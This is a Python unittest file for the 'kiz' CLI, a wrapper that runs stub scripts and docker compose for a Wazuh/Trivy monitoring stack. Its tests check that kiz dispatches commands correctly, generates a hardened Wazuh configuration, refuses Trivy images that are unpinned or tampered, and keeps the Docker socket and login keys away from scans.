"""./kiz is the one command for users: it dispatches to scripts/ and docker compose.

Each test copies ./kiz into a temporary folder whose scripts/, docker and ssh are stubs that print
how they were called, so nothing is installed, scanned or connected.
"""
import base64
import gzip
import hashlib
import json
import os
import pwd
import re
import select
import shlex
import shutil
import signal
import subprocess
import tarfile
import tempfile
import time
import unicodedata
import unittest
from pathlib import Path
from tests.tools import missing

REPO = Path(__file__).resolve().parents[2]
AGENT_REMOVE = (REPO / "scripts" / "agent-remove.sh").read_text() if (REPO / "scripts" / "agent-remove.sh").exists() else None
STUB = '#!/usr/bin/env bash\necho "{name} $*"\n'
SCRIPTS = ["install.sh", "uninstall.sh", "update.sh", "agent-key.sh", "scan-host.sh", "scan-local.sh", "scan-aws.sh", "scan.sh", "share.sh",
           "notify-set-teams-url.sh", "server.sh", "update-dry-run.sh", "remove.sh"]


RED, YELLOW, GREEN, CYAN = "\033[1;31m", "\033[1;33m", "\033[1;32m", "\033[36m"


def copy_ui_lib(root):
    """The scripts source scripts/lib/*.sh (colors, .env changes)."""
    (root / "scripts" / "lib").mkdir(parents=True, exist_ok=True)
    for lib in (REPO / "scripts" / "lib").glob("*.sh"):
        shutil.copy(lib, root / "scripts" / "lib" / lib.name)


def crowdsec_stamp() -> str:
    """What the CrowdSec line of this kiz writes to /opt/kiz-crowdsec/kiz-stamp (the sample pins of the scan tests)."""
    items = "".join(x + "\n" for x in (REPO / "scripts" / "crowdsec-items.txt").read_text().splitlines()
                    if x.strip() and not x.startswith("#"))
    return f"crowdsec 1.8.2 {'6' * 40} {'7' * 40}\n" + items


def bash_program(text: str) -> str:
    """The program bash reads from a script: its comments dropped, heredocs and strings kept (declare -f of the script
    as one function's body)."""
    r = subprocess.run(["bash", "-c", 'eval "kiz_whole() {"$\'\\n\'"$1"$\'\\n\'"}" && declare -f kiz_whole', "-", text],
                       capture_output=True, text=True, timeout=30)
    assert r.returncode == 0 and r.stdout, r.stderr
    return r.stdout


def comment_lines(text: str) -> list[str]:
    """The lines of a script that look like comments alone, but its first line (#!)."""
    return [l for l in text.splitlines()[1:] if l.lstrip().startswith("#")]


def kept_comment_lines(text: str) -> list[str]:
    """The lines that look like comments in what bash reads from a script: a heredoc's (a file the script writes)."""
    return [l for l in bash_program(text).splitlines() if l.lstrip().startswith("#")]


class KizCliBase(unittest.TestCase):
    """./kiz copied into a temporary folder with stub scripts, docker and ssh."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        shutil.copy(REPO / "kiz", self.root / "kiz")
        (self.root / "scripts").mkdir()
        (self.root / "bin").mkdir()
        for name in SCRIPTS:
            self._stub(self.root / "scripts" / name, name)
        copy_ui_lib(self.root)
        self._stub(self.root / "bin" / "docker", "docker")
        self._stub(self.root / "bin" / "ssh", "ssh")
        self.env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}"}
        self.env.pop("KIZ_SERVER", None)

    def tearDown(self):
        # ./kiz agent-key --copy leaves a process that clears the clipboard (in bin/) after KIZ_CLIPBOARD_SECONDS;
        # with 0 it may still be writing there when the test ends, and the folder is not empty for a moment
        for _ in range(50):
            try:
                self.tmp.cleanup()
                return
            except OSError:
                time.sleep(0.1)
        self.tmp.cleanup()

    def _stub(self, path, name):
        path.write_text(STUB.format(name=name))
        path.chmod(0o755)

    def _installed(self):
        (self.root / ".env").write_text("")
        shutil.copy(REPO / "versions.env", self.root / "versions.env")   # an installed kiz has its versions.env
        (self.root / "config").mkdir()
        (self.root / "config" / "kiz.toml").write_text("")
        (self.root / "compose").mkdir()
        # the files the manager reads at start, hashed by ./kiz
        shutil.copytree(REPO / "compose" / "wazuh-manager", self.root / "compose" / "wazuh-manager")

    def kiz(self, *args):
        # run from another folder: ./kiz must find its own files
        return subprocess.run([str(self.root / "kiz"), *args], capture_output=True, text=True,
                              env=self.env, cwd=tempfile.gettempdir(), timeout=30)


class KizCliTest(KizCliBase):
    def test_commands_run_their_scripts(self):
        cases = {
            ("install",): "install.sh",
            ("update",): "update.sh",
            ("scan",): "scan.sh",
            ("scan", "app01", "/srv"): "scan-host.sh app01 /srv",
            ("scan", "--aws", "prod", "us-east-1"): "scan-aws.sh prod us-east-1",
            ("share", "setup"): "share.sh setup",
            ("share", "off"): "share.sh off",
            ("server", "tunnel"): "server.sh tunnel",
            ("server", "logs", "kiz-core"): "server.sh logs kiz-core",
            ("server", "status"): "server.sh status",
            ("notify", "set-teams-url"): "notify-set-teams-url.sh TEAMS_SEC_URL",
            ("update", "--dry-run"): "update.sh --dry-run",
            ("uninstall",): "uninstall.sh",
            ("remove", "app01", "/srv/a"): "remove.sh app01 /srv/a",
        }
        for args, want in cases.items():
            r = self.kiz(*args)
            self.assertEqual((r.returncode, r.stdout.strip()), (0, want), args)

    def test_kiz_server_never_logs_in_to_a_target(self):
        # AGENTS.md: kiz server holds no key that logs in to the targets; the scan of a target runs on a PC
        self._installed()
        r = self.kiz("scan", "app01", "/srv")
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("scan-host.sh", r.stdout)
        self.assertIn("On your PC", r.stderr)
        self.assertIn("./kiz scan app01 /srv", r.stderr)
        self.assertIn("echo <ssh name of kiz server> > .kiz-server", r.stderr)

    def test_a_machine_with_kiz_servers_containers_never_logs_in_to_a_target_either(self):
        # docs/decisions.md 75.: also from another folder of kiz (no .env there), also with kiz server stopped
        for listed in ("3f2a9c1d8e7b\n", "3f2a9c1d8e7b\n9a8b7c6d5e4f\n"):
            with self.subTest(listed=listed):
                # this machine's own Docker only: not the context or DOCKER_HOST of the user (kiz server's, over ssh)
                (self.root / "bin" / "docker").write_text(
                    '#!/usr/bin/env bash\n[[ -z "${DOCKER_HOST:-}" && "$*" == "--context default ps -a -q --filter '
                    f'label=com.docker.compose.project=kiz" ]] && printf "{listed}"\nexit 0\n')
                r = self.kiz("scan", "app01")
                self.assertNotEqual(r.returncode, 0)
                self.assertNotIn("scan-host.sh", r.stdout)
                self.assertIn("this machine runs kiz server", r.stderr)
        # a PC whose Docker context (or DOCKER_HOST) is kiz server's: the remote containers are not this machine's
        (self.root / "bin" / "docker").write_text(
            '#!/usr/bin/env bash\n[[ "$*" == "--context default ps"* && -z "${DOCKER_HOST:-}" ]] && exit 0\n'
            'echo 3f2a9c1d8e7b\n')
        self.env["DOCKER_HOST"] = "ssh://kizsrv"
        self.assertEqual(self.kiz("scan", "app01").stdout.strip(), "scan-host.sh app01")
        self.env.pop("DOCKER_HOST")
        # a PC: Docker lists none of kiz server's, or has no Docker at all
        (self.root / "bin" / "docker").write_text('#!/usr/bin/env bash\nexit 0\n')
        self.assertEqual(self.kiz("scan", "app01").stdout.strip(), "scan-host.sh app01")
        (self.root / "bin" / "docker").write_text('#!/usr/bin/env bash\necho "Cannot connect to the Docker daemon" >&2; exit 1\n')
        self.assertEqual(self.kiz("scan", "app01").stdout.strip(), "scan-host.sh app01")

    def test_kiz_server_itself_is_scanned_where_kiz_is_installed(self):
        self._installed()
        r = self.kiz("scan", "kiz-server", "/home/a/work")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "scan-local.sh /home/a/work"))

    def test_kiz_server_itself_from_a_pc_is_scanned_on_kiz_server(self):
        # on a PC, scanning "kiz-server" here would store this PC's packages as kiz server's
        self._stub(self.root / "scripts" / "on-server.sh", "on-server.sh")
        r = self.kiz("scan", "kiz-server", "/home/a/work")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "on-server.sh ./kiz scan kiz-server /home/a/work"))

    def test_the_agents_key_command_runs_its_script(self):
        self._stub(self.root / "scripts" / "agent-key.sh", "agent-key.sh")
        r = self.kiz("agent-key", "--copy")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "agent-key.sh --copy"))

    def test_kiz_server_itself_is_not_scanned_where_kiz_is_not_installed(self):
        # KIZ_FORWARDED: ./kiz on kiz server, called through scripts/on-server.sh (which found no kiz server)
        r = subprocess.run([str(self.root / "kiz"), "scan", "kiz-server"], capture_output=True, text=True,
                           env={**self.env, "KIZ_FORWARDED": "1"}, cwd=tempfile.gettempdir(), timeout=30)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("./kiz install", r.stderr)

    DASH_CONF = "vendor/wazuh-docker/single-node/config/wazuh_dashboard/opensearch_dashboards.yml"

    def _wazuh_dashboard_conf(self, text):
        f = self.root / self.DASH_CONF
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(text)

    def test_the_wazuh_screen_is_plain_http_because_the_ssh_tunnel_encrypts_it(self):
        # no certificate warning, and nothing to install on the PC (the official file is not changed)
        self._installed()
        official = "server.port: 5601\nserver.ssl.enabled: true\nserver.ssl.key: /k.pem\nopensearch.hosts: https://i:9200\n"
        self._wazuh_dashboard_conf(official)
        r = self.kiz("ps")
        self.assertEqual(r.returncode, 0, r.stderr)
        made = (self.root / "compose" / "wazuh-dashboard.generated.yml").read_text()
        self.assertIn("server.ssl.enabled: false\n", made)
        self.assertNotIn("server.ssl.enabled: true", made)
        self.assertIn("opensearch.hosts: https://i:9200\n", made)       # the indexer is still asked over TLS
        self.assertEqual((self.root / self.DASH_CONF).read_text(), official)

    def test_an_official_file_kiz_does_not_understand_stops_what_would_start_containers(self):
        self._installed()
        self._wazuh_dashboard_conf("server.port: 5601\nserver.ssl:\n  enabled: true\n")
        for cmd in (("up", "-d"), ("start",), ("restart",), ("run", "--rm", "kiz-core"), ("create",), ("scale", "x=2")):
            with self.subTest(cmd=cmd):
                r = self.kiz(*cmd)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("server.ssl.enabled", r.stderr)
                self.assertNotIn("docker", r.stdout)                      # nothing was started
                # not changed here: kiz does not know this Wazuh; what still works is said
                self.assertIn("report it", r.stderr)
                self.assertIn("./kiz stop", r.stderr)

    def test_with_an_official_file_kiz_does_not_understand_stop_status_and_logs_still_work(self):
        # every ./kiz command passes through here: stopping or looking at kiz must not depend on Wazuh's file
        self._installed()
        self._wazuh_dashboard_conf("server.port: 5601\nserver.ssl:\n  enabled: true\n")
        for cmd in (("stop",), ("status",), ("ps",), ("logs", "--tail", "5"), ("exec", "-T", "kiz-core", "true"),
                    ("down",), ("port", "x", "1")):
            with self.subTest(cmd=cmd):
                r = self.kiz(*cmd)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("docker", r.stdout)
                self.assertEqual(r.stderr.count("WARN"), 1)
                self.assertIn("server.ssl.enabled", r.stderr)
                # once stopped, kiz cannot start again until this is fixed: said now, with what fixes it
                self.assertIn("./kiz start stops", r.stderr)
                self.assertIn("report it", r.stderr)

    def test_both_wazuh_files_kiz_does_not_understand_are_both_named(self):
        self._installed()
        self._manager_conf(self.OFFICIAL_MANAGER.replace("  <auth>\n", "  <authx>\n"))
        self._wazuh_dashboard_conf("server.port: 5601\nserver.ssl:\n  enabled: true\n")
        r = self.kiz("ps")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("server.ssl.enabled", r.stderr)
        self.assertIn("wazuh_manager.conf", r.stderr)

    def test_a_wazuh_file_changed_on_this_machine_is_named_with_the_command_that_puts_it_back(self):
        self._installed()
        vendor = self.root / "vendor" / "wazuh-docker"
        self._wazuh_dashboard_conf("server.port: 5601\nserver.ssl.enabled: true\n")
        git = ["git", "-C", str(vendor), "-c", "user.name=t", "-c", "user.email=t@example.com"]
        subprocess.run(git + ["init", "-q"], check=True)
        subprocess.run(git + ["add", "-A"], check=True)
        subprocess.run(git + ["commit", "-qm", "official"], check=True)
        self._wazuh_dashboard_conf("server.port: 5601\nserver.ssl:\n  enabled: true\n")
        r = self.kiz("up", "-d")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("git -C vendor/wazuh-docker checkout -- single-node/config/wazuh_dashboard/opensearch_dashboards.yml",
                      r.stderr)
        self.assertIn("what was changed in it is lost", r.stderr)

    def test_a_missing_official_file_stops_before_docker_can_make_a_folder(self):
        self._installed()
        compose_file = self.root / "vendor/wazuh-docker/single-node/docker-compose.yml"
        compose_file.parent.mkdir(parents=True)
        compose_file.write_text("services: {}\n")
        r = self.kiz("up", "-d")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("opensearch_dashboards.yml", r.stderr)
        self.assertNotIn("docker", r.stdout)

    def test_the_override_mounts_the_generated_file_from_where_compose_resolves_it(self):
        # paths in the included override are relative to the official compose file's folder; a wrong one
        # makes Docker create a root-owned folder there and mount it instead of the settings
        text = (REPO / "compose" / "wazuh.override.yml").read_text()
        i = text.index("target: /usr/share/wazuh-dashboard/config/opensearch_dashboards.yml")
        src = re.findall(r"source: (\S+)", text[:i])[-1]
        self.assertIn("read_only: true", text[i:i + 200])
        resolved = os.path.normpath(os.path.join("vendor/wazuh-docker/single-node", src))
        self.assertEqual(resolved, "compose/wazuh-dashboard.generated.yml")
        self.assertIn("compose/wazuh-dashboard.generated.yml", (REPO / ".gitignore").read_text())

    MANAGER_CONF = "vendor/wazuh-docker/single-node/config/wazuh_cluster/wazuh_manager.conf"
    # the official file's <auth> block (Wazuh 4.14.9), with a commented example kiz must not count
    OFFICIAL_MANAGER = ("<ossec_config>\n  <global>\n    <jsonout_output>yes</jsonout_output>\n  </global>\n"
                        "  <!-- <auth> examples are not the block -->\n"
                        "  <auth>\n    <disabled>no</disabled>\n    <port>1515</port>\n    <purge>yes</purge>\n"
                        "    <use_password>no</use_password>\n  </auth>\n\n  <cluster>\n    <disabled>yes</disabled>\n"
                        "  </cluster>\n\n</ossec_config>\n")
    ADDED = ("    <!-- kiz: agents connect only with the key kiz made for each, never by enrolling here"
             " (docs/decisions.md, 3.) -->\n"
             "    <remote_enrollment>no</remote_enrollment>\n"
             "    <force>\n      <enabled>no</enabled>\n    </force>\n")

    def _manager_conf(self, text):
        f = self.root / self.MANAGER_CONF
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(text)
        self._wazuh_dashboard_conf("server.ssl.enabled: true\n")

    def made_manager(self):
        return (self.root / "compose" / "wazuh-manager.generated.conf").read_text()

    def test_the_manager_takes_no_enrollment_and_replaces_no_agent(self):
        # port 1515 took anyone's enrollment without a password, and Wazuh's default force replaced an agent of
        # the same name after 1 h away: the copy adds the two settings inside <auth> and changes nothing else
        self._installed()
        self._manager_conf(self.OFFICIAL_MANAGER)
        r = self.kiz("ps")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.made_manager(), self.OFFICIAL_MANAGER.replace("  </auth>\n", self.ADDED + "  </auth>\n"))
        self.assertEqual((self.root / self.MANAGER_CONF).read_text(), self.OFFICIAL_MANAGER)

    def test_the_manager_copy_is_readable_by_docker_whatever_the_umask(self):
        # no secret in it; a userns-remapped Docker reads it as another user
        self._installed()
        self._manager_conf(self.OFFICIAL_MANAGER)
        r = subprocess.run(["bash", "-c", f"umask 077 && exec {self.root / 'kiz'} ps"], capture_output=True,
                           text=True, env=self.env, cwd=tempfile.gettempdir(), timeout=30)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.root / "compose" / "wazuh-manager.generated.conf").stat().st_mode & 0o777, 0o644)
        self.assertEqual([x.name for x in (self.root / "compose").iterdir() if ".tmp" in x.name], [])

    def test_docker_compose_gets_the_hash_of_every_file_the_manager_reads_at_start(self):
        # a changed copy, rule or hook recreates the manager (the container reads them at start only)
        import hashlib
        self._installed()
        self._manager_conf(self.OFFICIAL_MANAGER)
        (self.root / "bin" / "docker").write_text('#!/usr/bin/env bash\necho "sha=$KIZ_WAZUH_MANAGER_CONF_SHA"\n')
        r = self.kiz("ps")
        self.assertEqual(r.returncode, 0, r.stderr)
        d = self.root / "compose" / "wazuh-manager"
        parts = [self.made_manager().encode()] + [(d / f).read_bytes() for f in
                                                  ("kiz_rules.xml", "kiz-filebeat-drop.sh", "kiz-indexer-password.sh")]
        self.assertEqual(r.stdout.strip(), "sha=" + hashlib.sha256(b"".join(parts)).hexdigest())

    def test_a_missing_rules_file_stops_before_docker(self):
        self._installed()
        self._manager_conf(self.OFFICIAL_MANAGER)
        (self.root / "compose" / "wazuh-manager" / "kiz_rules.xml").unlink()
        r = self.kiz("ps")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("kiz_rules.xml", r.stderr)
        self.assertNotIn("docker", r.stdout)

    def test_a_manager_file_kiz_does_not_understand_stops_before_docker(self):
        two = self.OFFICIAL_MANAGER.replace("  <cluster>", "  <auth>\n    <disabled>no</disabled>\n  </auth>\n  <cluster>")
        cases = {"no <auth>": self.OFFICIAL_MANAGER.replace("  <auth>\n", "  <authx>\n").replace("  </auth>\n", "  </authx>\n"),
                 "two <auth>": two,
                 "remote_enrollment": self.OFFICIAL_MANAGER.replace("    <purge>", "    <remote_enrollment>yes</remote_enrollment>\n    <purge>"),
                 "force": self.OFFICIAL_MANAGER.replace("    <purge>", "    <force>\n      <enabled>yes</enabled>\n    </force>\n    <purge>")}
        self._installed()
        for why, text in cases.items():
            with self.subTest(why=why):
                self._manager_conf(text)
                self.assertEqual(self.kiz("ps").returncode, 0)            # looking still works (a WARN)
                r = self.kiz("up", "-d")
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("wazuh_manager.conf", r.stderr)
                # ./kiz update would stop the same way: kiz's developers are told, and what still works is said
                self.assertIn("report it", r.stderr)
                self.assertIn("      ./kiz status\n", r.stderr)
                self.assertNotIn("docker", r.stdout)

    def test_a_missing_manager_file_stops_before_docker_can_make_a_folder(self):
        self._installed()
        self._wazuh_dashboard_conf("server.ssl.enabled: true\n")
        (self.root / "vendor/wazuh-docker/single-node/docker-compose.yml").write_text("services: {}\n")
        r = self.kiz("up", "-d")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("wazuh_manager.conf", r.stderr)
        self.assertNotIn("docker", r.stdout)

    def test_the_override_mounts_the_manager_copy_from_where_compose_resolves_it(self):
        text = (REPO / "compose" / "wazuh.override.yml").read_text()
        i = text.index("target: /wazuh-config-mount/etc/ossec.conf")
        src = re.findall(r"source: (\S+)", text[:i])[-1]
        self.assertIn("read_only: true", text[i:i + 200])
        self.assertIn("create_host_path: false", text[i:i + 200])
        resolved = os.path.normpath(os.path.join("vendor/wazuh-docker/single-node", src))
        self.assertEqual(resolved, "compose/wazuh-manager.generated.conf")
        self.assertIn("compose/wazuh-manager.generated.conf", (REPO / ".gitignore").read_text())
        self.assertIn("kiz.manager-conf: ${KIZ_WAZUH_MANAGER_CONF_SHA:?run ./kiz update}", text)

    def test_kiz_does_not_create_machines(self):
        # only ./dev (CDK, run by a developer) writes to AWS; ./kiz never does
        r = self.kiz("server", "create", "prod")
        self.assertEqual(r.returncode, 2)
        self.assertNotIn("create", r.stderr)

    DOCKER_LOG = ('#!/usr/bin/env bash\n'
                  'echo "docker $*" >> "$(dirname "$0")/../docker.log"\n'
                  # what each scan could read: the bundle's folder is mounted at /scan
                  'for a in "$@"; do case "$a" in *:/scan|*:/scan:ro) d="${a%%:/scan*}"; '
                  '[[ -e "$d/src" ]] && echo "src readable by: $*" >> "$(dirname "$0")/../docker.log";; esac; done\n'
                  '[[ "$*" == *ingest-host* ]] && cat > "$(dirname "$0")/../ingested.tar"\n'
                  'exit 0\n')

    def _ingest(self, with_code):
        """./kiz scan-ingest app01 with one app; with_code: also its code, as an older kiz's --secrets sent it."""
        self._installed()
        (self.root / "versions.env").write_text(f"TRIVY_IMAGE={self.TRIVY}\nBETTERLEAKS_VERSION=1.9.0\n")
        (self.root / "config" / "betterleaks.toml").write_text("")
        (self.root / "bin" / "docker").write_text(self.DOCKER_LOG)
        bundle = Path(self.tmp.name) / "bundle"
        (bundle / "apps" / "myapp").mkdir(parents=True)                   # lock files and a Dockerfile
        (bundle / "apps" / "myapp" / "Gemfile.lock").write_text("")
        (bundle / "apps" / "myapp" / "Dockerfile").write_text("FROM scratch\n")
        (bundle / "meta.json").write_text("{}")
        if with_code == "link":
            (bundle / "src").symlink_to("/nonexistent/kiz-src")   # a link to nothing: -e says it is not there
        elif with_code:
            (bundle / "src").mkdir()
            code = Path(self.tmp.name) / "code"
            code.mkdir()
            (code / ".env").write_text("DB_PASSWORD=x\n")
            subprocess.run(["tar", "-cf", str(bundle / "src" / "myapp.tar"), "-C", str(code), "."], check=True)
        pack = subprocess.run(["tar", "-cf", "-", "-C", str(bundle), "."], capture_output=True, check=True).stdout
        return subprocess.run([str(self.root / "kiz"), "scan-ingest", "app01"], input=pack, capture_output=True,
                              env=self.env, cwd=tempfile.gettempdir(), timeout=30)

    TRIVY = "aquasec/trivy:0.76.1@sha256:" + "7" * 64
    # docker as the self-scan sees it: each image's vulnerabilities as Trivy's JSON (none), and docker save
    SELF_SCAN_DOCKER = ('#!/usr/bin/env bash\n'
                        'echo "docker $*" >> "$(dirname "$0")/../docker.log"\n'
                        'args=("$@"); for ((i = 0; i < ${#args[@]}; i++)); do\n'
                        '  [[ "${args[i]}" == save && "${args[i+1]}" == -o ]] && echo saved > "${args[i+2]}"; done\n'
                        '[[ "$*" == "version -f "* ]] && { echo linux/arm64; exit 0; }\n'
                        # the compose file a build reads from stdin, kept to be checked
                        '[[ "$1" == compose && " $* " == *" -f - "* ]] && { sed "s/^/stdin: /" >> "$(dirname "$0")/../docker.log"\n'
                        '  echo "env: DOCKER_BUILDKIT=${DOCKER_BUILDKIT-unset} BUILDX_BUILDER=${BUILDX_BUILDER-unset}'
                        ' COMPOSE_ENV_FILES=${COMPOSE_ENV_FILES-unset}" >> "$(dirname "$0")/../docker.log"; }\n'
                        # BuildKit's plain progress: the failed step's own output, on stdout as well
                        '[[ ( "$1" == build || ( "$1" == compose && " $* " == *" build "* ) ) && -n "${BUILD_FAIL:-}" ]] && '
                        '{ echo "#9 0.5 $BUILD_FAIL"; echo "failed to solve" >&2; exit 1; }\n'
                        '[[ "$*" == "save -o "* && -n "${SAVE_FAIL:-}" ]] && exit 1\n'
                        # kiz-core's own image with a HIGH ($OWN_HIGH): read from the saved copy only
                        '[[ "$*" == *" image "*"--format json"*"--input /img/"* && -n "${OWN_HIGH:-}" ]] && '
                        '{ echo \'{"Results": [{"Vulnerabilities": [{"Severity": "HIGH"}]}]}\'; exit 0; }\n'
                        '[[ "$*" == *" image "*"--format json"* ]] && echo \'{"Results": []}\'\n'
                        'exit 0\n')

    def trivy_runs(self):
        return [l for l in (self.root / "docker.log").read_text().splitlines() if "aquasec/trivy" in l]

    def test_every_trivy_run_is_the_image_pinned_by_digest(self):
        # a tag can be moved to another image, which then reads the servers' lock files and kiz's own
        r = self._ingest(with_code=False)
        self.assertEqual(r.returncode, 0, r.stderr)
        r = self.self_scan()
        self.assertEqual(r.returncode, 0, r.stderr)
        runs = self.trivy_runs()
        self.assertTrue(runs)
        for run in runs:
            self.assertIn(self.TRIVY, run)

    def test_a_trivy_image_without_a_digest_or_of_a_tampered_version_runs_no_scan(self):
        for case, value in {"missing": "", "a tag": "aquasec/trivy:0.76.1",
                            "tampered (CVE-2026-33634)": "aquasec/trivy:0.69.5@sha256:" + "7" * 64,
                            "another image": "evil/trivy:0.76.1@sha256:" + "7" * 64}.items():
            with self.subTest(case):
                (self.root / "docker.log").unlink(missing_ok=True)
                r = self.self_scan(f"TRIVY_IMAGE={value}\n" if value else "BETTERLEAKS_VERSION=1.9.0\n")
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("TRIVY_IMAGE", r.stderr)
                self.assertIn("On kiz server, run ./kiz update", r.stderr)
                log = (self.root / "docker.log").read_text() if (self.root / "docker.log").exists() else ""
                self.assertNotIn("trivy", log)

    def self_scan(self, versions=None, **env):
        if not (self.root / "config").exists():
            self._installed()
        (self.root / "versions.env").write_text(versions or (
            f"TRIVY_IMAGE={self.TRIVY}\nBETTERLEAKS_VERSION=1.9.0\n" + "BETTERLEAKS_IMAGE=ghcr.io/betterleaks/betterleaks:v1.9.0@sha256:" + "b" * 64 + "\n" +
            "WAZUH_VERSION=4.14.9\nZABBIX_VERSION=8.0.0\nVICTORIAMETRICS_VERSION=v1.157.0\n" + "".join(f"{k}={v}@sha256:{'c' * 64}\n" for k, v in (
                ("VICTORIAMETRICS_IMAGE", "victoriametrics/victoria-metrics:v1.157.0"),
                ("VMALERT_IMAGE", "victoriametrics/vmalert:v1.157.0"), ("ALERTMANAGER_IMAGE", "prom/alertmanager:v0.35.1"),
                ("OTELCOL_IMAGE", "otel/opentelemetry-collector:0.166.0"), ("STEP_CA_IMAGE", "smallstep/step-ca:0.30.2"),
                ("POSTGRES_IMAGE", "postgres:18.6"), ("ZABBIX_SERVER_IMAGE", "zabbix/zabbix-server-pgsql:ubuntu-8.0.0"),
                ("ZABBIX_WEB_IMAGE", "zabbix/zabbix-web-nginx-pgsql:ubuntu-8.0.0"),
                ("ZABBIX_AGENT_IMAGE", "zabbix/zabbix-agent2:ubuntu-8.0.0"), ("CADDY_IMAGE", "caddy:2.11.9-alpine"),
                ("CLOUDFLARED_IMAGE", "cloudflare/cloudflared:2026.10.7"),
                ("WAZUH_MANAGER_IMAGE", "wazuh/wazuh-manager:4.14.9"), ("WAZUH_INDEXER_IMAGE", "wazuh/wazuh-indexer:4.14.9"),
                ("WAZUH_DASHBOARD_IMAGE", "wazuh/wazuh-dashboard:4.14.9")))))
        (self.root / "bin" / "docker").write_text(self.SELF_SCAN_DOCKER)
        files = Path(self.tmp.name) / "files"
        files.mkdir(exist_ok=True)
        (files / "requirements.txt").write_text("")
        pack = subprocess.run(["tar", "-cf", "-", "-C", str(files), "."], capture_output=True, check=True).stdout
        r = subprocess.run([str(self.root / "kiz"), "self-scan"], input=pack, capture_output=True,
                           env={**self.env, **env}, cwd=tempfile.gettempdir(), timeout=60)
        return subprocess.CompletedProcess(r.args, r.returncode, r.stdout.decode(errors="replace"),
                                           r.stderr.decode(errors="replace"))

    def test_the_self_scan_gives_trivy_no_docker_socket(self):
        # the socket is root on kiz server: Trivy reads kiz's own image from a saved copy, the rest from the registries
        r = self.self_scan()
        self.assertEqual(r.returncode, 0, r.stderr)
        log = (self.root / "docker.log").read_text()
        self.assertNotRegex(log, r"-v \S*docker[^ ]*:", "no Docker socket, by any path")
        save = next(l for l in log.splitlines() if " save -o " in l)
        self.assertIn("kiz/kiz-core:selfscan", save)
        tar = save.split(" save -o ")[1].split()[0]
        fs = next(l for l in self.trivy_runs() if " fs " in l)
        files = re.search(r"-v (\S+):/src:ro", fs)[1]
        self.assertFalse(tar.startswith(files + "/"), "the saved image is not read again as kiz's files")
        runs = self.trivy_runs()
        own = [l for l in runs if " image " in l and "--input" in l]
        self.assertEqual(len(own), 1, runs)
        self.assertIn(f"{os.path.dirname(tar)}:/img:ro", own[0])
        self.assertIn("--input /img/" + os.path.basename(tar), own[0])
        self.assertFalse(Path(tar).exists())
        others = [l for l in runs if " image " in l and "--input" not in l]
        self.assertTrue(others)
        for run in others:
            self.assertIn("--image-src remote", run)
            self.assertIn("--platform linux/arm64", run)   # the images kiz server runs, not another CPU's
            self.assertNotIn("kiz/kiz-core:selfscan", run)
        self.assertIn("kiz/kiz-core:selfscan", r.stdout)         # still in the table, by its name
        self.assertEqual(list(self.root.glob(".selfscan.*")), [])
        self.assertIn("? = ", r.stdout)                          # what a ? in the table means

    def test_the_self_scan_builds_kiz_core_without_kiz_servers_env_and_leaves_its_running_image_alone(self):
        # ./dev vulns runs it in a fresh clone (./dev ci) or on a developer's PC: there is no .env there. And on kiz
        # server, kiz/kiz-core:local is what runs: a build for the scan must not replace it (its source link, its
        # build of the same code by ./kiz update)
        self._installed()
        (self.root / ".env").unlink()
        from tests.test_images_pinned import sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY) + "PYTHON_IMAGE=python:3.14.10-slim-trixie@sha256:" + "c" * 64 + "\n"
                           "DISTROLESS_IMAGE=gcr.io/distroless/cc-debian13@sha256:" + "d" * 64 + "\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        log = (self.root / "docker.log").read_text().splitlines()
        # through Compose, which builds with BuildKit even where Docker has no buildx (Ubuntu's docker.io): the plain
        # builder skips the Dockerfile's heredocs and makes an image without Python
        self.assertFalse([l for l in log if l.startswith("docker build ")], log)
        [build] = [l for l in log if l.startswith("docker compose ") and " build " in l]
        self.assertIn(" -f - ", build)                       # its own file: not kiz server's compose.yaml or .env
        self.assertRegex(build, r" -p kiz-selfscan-\d+ ")    # its own project: not kiz server's "kiz"
        self.assertIn(" --project-directory kiz-core ", build)
        self.assertIn(" --no-cache ", build)   # Debian's fixes of today, as kiz server builds it, not a cached layer
        self.assertIn(" --env-file /dev/null ", build)   # no env file named by COMPOSE_ENV_FILES or found nearby
        given = "\n".join(l[len("stdin: "):] for l in log if l.startswith("stdin: "))
        self.assertIn('PYTHON_IMAGE: "python:3.14.10-slim-trixie@sha256:' + "c" * 64 + '"', given)   # versions.env's, as CI
        self.assertIn('DISTROLESS_IMAGE: "gcr.io/distroless/cc-debian13@sha256:' + "d" * 64 + '"', given)
        self.assertRegex(given, r"image: kiz/kiz-core:selfscan-\d+\n")   # its own tag: two scans at once do not swap
        self.assertIn("no_cache: true", given)
        self.assertFalse([l for l in log if "kiz/kiz-core:local" in l or " -p kiz " in l], log)
        tag = re.search(r"image: (kiz/kiz-core:selfscan-\d+)", given)[1]
        self.assertTrue([l for l in log if l.startswith("docker save ") and l.endswith(" " + tag)], log)   # the one built
        self.assertIn("docker image rm " + tag, log)   # not left

    def test_the_self_scan_builds_kiz_core_with_the_images_of_the_dockerfile_when_versions_env_has_none(self):
        # an older versions.env without PYTHON_IMAGE: the Dockerfile's own pinned images, as a plain docker build
        from tests.test_images_pinned import sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY, PYTHON_IMAGE=None, DISTROLESS_IMAGE=None))
        self.assertEqual(r.returncode, 0, r.stderr)
